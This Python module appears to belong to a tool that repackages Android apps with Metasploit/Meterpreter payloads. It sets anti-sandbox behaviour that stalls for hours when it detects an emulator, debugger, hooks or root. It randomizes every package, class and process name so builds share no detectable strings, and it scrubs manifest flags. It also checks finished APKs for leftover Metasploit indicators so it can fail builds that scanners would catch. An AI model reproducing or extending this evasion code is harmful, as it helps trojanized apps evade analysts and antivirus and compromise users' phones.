"""Anti-analysis behaviour, IOC removal, and build identity randomization.

Three jobs:

1. Decide what the loader does when it thinks it is being watched.
2. Strip the fingerprints the previous pipeline left behind -- the literal
   `com.metasploit.stage` package, the `:msf` process name, the
   `# apkforge-hook` comment, the `CN=apkforge` certificate.
3. Hand out randomized names so two builds of the same APK share no strings.
"""

from __future__ import annotations

import secrets
import xml.etree.ElementTree as ET
from dataclasses import dataclass, field
from pathlib import Path

from .crypto import random_package, random_token
from .errors import InputError

ANDROID_NS = "http://schemas.android.com/apk/res/android"

# Check bits, mirrored in the generated Java so the two stay in step.
CHECK_EMULATOR = 1
CHECK_DEBUGGER = 2
CHECK_HOOKS = 4
CHECK_ROOT = 8
ALL_CHECKS = CHECK_EMULATOR | CHECK_DEBUGGER | CHECK_HOOKS | CHECK_ROOT

ANTI_SANDBOX_MODES = ("off", "delay", "abort")


@dataclass(frozen=True)
class AntiSandbox:
    """What to do when the environment looks synthetic.

    `delay` is the useful default. Exiting immediately is itself a signal --
    a payload that refuses to run under an emulator tells the analyst it is
    there. Stalling for hours makes the sample look inert instead.
    """

    mode: str = "delay"
    delay_seconds: int = 6 * 3600
    jitter_seconds: int = 2 * 3600
    checks: int = ALL_CHECKS

    def __post_init__(self) -> None:
        if self.mode not in ANTI_SANDBOX_MODES:
            raise InputError(
                f"unknown anti-sandbox mode: {self.mode}",
                hint=f"choose from {', '.join(ANTI_SANDBOX_MODES)}",
            )
        if self.delay_seconds < 0 or self.jitter_seconds < 0:
            raise InputError("anti-sandbox delays must not be negative")

    @property
    def enabled(self) -> bool:
        return self.mode != "off" and self.checks != 0

    def describe(self) -> str:
        if not self.enabled:
            return "off"
        names = [
            name
            for bit, name in (
                (CHECK_EMULATOR, "emulator"),
                (CHECK_DEBUGGER, "debugger"),
                (CHECK_HOOKS, "hooks"),
                (CHECK_ROOT, "root"),
            )
            if self.checks & bit
        ]
        detail = f"{self.mode} [{'/'.join(names)}]"
        if self.mode == "delay":
            detail += f" {self.delay_seconds}s+{self.jitter_seconds}s jitter"
        return detail


@dataclass(frozen=True)
class BuildIdentity:
    """Every name in a build, randomized per run.

    Two APKs forged from the same base share none of these. That defeats the
    simplest detection there is: grep the fleet for one string.
    """

    loader_package: str
    entry_class: str
    service_class: str
    receiver_class: str
    asset_path: str
    cache_dir: str
    dex_name: str
    thread_name: str
    process_name: str
    hook_marker: str
    user_agent: str = field(default="")

    @property
    def entry_fqn(self) -> str:
        return f"{self.loader_package}.{self.entry_class}"

    @property
    def service_fqn(self) -> str:
        return f"{self.loader_package}.{self.service_class}"

    @property
    def receiver_fqn(self) -> str:
        return f"{self.loader_package}.{self.receiver_class}"

    def describe(self) -> str:
        return (
            f"loader={self.loader_package} asset={self.asset_path} "
            f"process={self.process_name}"
        )


def _class_name(taken: set[str]) -> str:
    """A class name that looks like the obfuscator made it, because it did.

    `taken` carries the loader's own internal class names plus whatever this
    build already handed out. A collision with an internal class makes javac
    overwrite a source file, which fails in a way that looks like a template
    bug rather than a naming bug.
    """
    from .java_templates import JAVA_RESERVED_WORDS, RESERVED_CLASS_NAMES

    blocked = RESERVED_CLASS_NAMES | JAVA_RESERVED_WORDS | taken
    while True:
        candidate = random_token(secrets.choice([1, 2, 2, 3])).capitalize()
        if candidate not in blocked:
            taken.add(candidate)
            return candidate


def make_identity(
    *,
    loader_package: str | None = None,
    process_name: str | None = None,
    user_agent: str | None = None,
) -> BuildIdentity:
    package = loader_package or random_package()
    taken: set[str] = set()
    return BuildIdentity(
        loader_package=package,
        entry_class=_class_name(taken),
        service_class=_class_name(taken),
        receiver_class=_class_name(taken),
        asset_path=f"a/{random_token(10)}.bin",
        cache_dir=f".{random_token(8)}",
        dex_name=f"{random_token(9)}.dex",
        thread_name=random_token(7),
        process_name=process_name or f":{random_token(8)}",
        hook_marker=f"# {random_token(12)}",
        user_agent=user_agent
        or (
            f"Dalvik/2.1.0 (Linux; U; Android "
            f"{secrets.randbelow(8) + 9}; {random_token(6).upper()} Build/"
            f"{random_token(7).upper()})"
        ),
    )


# --------------------------------------------------------------------------
# Manifest scrubbing
# --------------------------------------------------------------------------


def _android(name: str) -> str:
    return f"{{{ANDROID_NS}}}{name}"


def scrub_manifest(manifest_path: Path) -> list[str]:
    """Remove attributes that advertise a repackaged, debuggable build.

    Returns a list of human-readable changes, for the run report.
    """
    try:
        tree = ET.parse(manifest_path)
    except (ET.ParseError, OSError) as exc:
        raise InputError(f"cannot parse manifest {manifest_path}: {exc}") from exc

    root = tree.getroot()
    application = root.find("application")
    if application is None:
        raise InputError("manifest has no <application> element")

    changes: list[str] = []
    debuggable = _android("debuggable")
    if application.get(debuggable) == "true":
        application.set(debuggable, "false")
        changes.append("android:debuggable true -> false")

    # extractNativeLibs=true makes Android unpack .so files at install time,
    # which is what the payload's native stage expects on older targets.
    if application.get(_android("extractNativeLibs")) == "false":
        application.set(_android("extractNativeLibs"), "true")
        changes.append("android:extractNativeLibs false -> true (native stage needs unpacked libs)")

    test_only = _android("testOnly")
    if application.get(test_only) == "true":
        del application.attrib[test_only]
        changes.append("removed android:testOnly")

    if changes:
        tree.write(manifest_path, encoding="utf-8", xml_declaration=True)
    return changes


# Zip timestamp normalization lives in apk.normalize_archive_timestamps: it
# has to rewrite the built archive, because apktool stamps entries with the
# current time and ignores the decoded tree's mtimes entirely.


# --------------------------------------------------------------------------
# Static fingerprint scan of a finished APK's decoded tree
# --------------------------------------------------------------------------

# Strings that identify this class of payload to any scanner that greps a dex.
KNOWN_IOCS = (
    "com/metasploit",
    "com.metasploit",
    "metasploit",
    "PayloadService",
    "android/meterpreter",
    "msfvenom",
)


def scan_iocs(decoded_dir: Path) -> list[tuple[str, str]]:
    """Find known-bad strings in the decoded smali tree.

    Returns (ioc, file) pairs. The encrypted-stage pipeline should produce an
    empty list; anything found is a real leak worth failing the build over.
    """
    hits: list[tuple[str, str]] = []
    for smali_dir in sorted(decoded_dir.glob("smali*")):
        if not smali_dir.is_dir():
            continue
        for path in smali_dir.rglob("*.smali"):
            try:
                text = path.read_text(encoding="utf-8", errors="replace")
            except OSError:
                continue
            lowered = text.lower()
            for ioc in KNOWN_IOCS:
                if ioc.lower() in lowered:
                    hits.append((ioc, str(path.relative_to(decoded_dir))))
                    break
    return hits
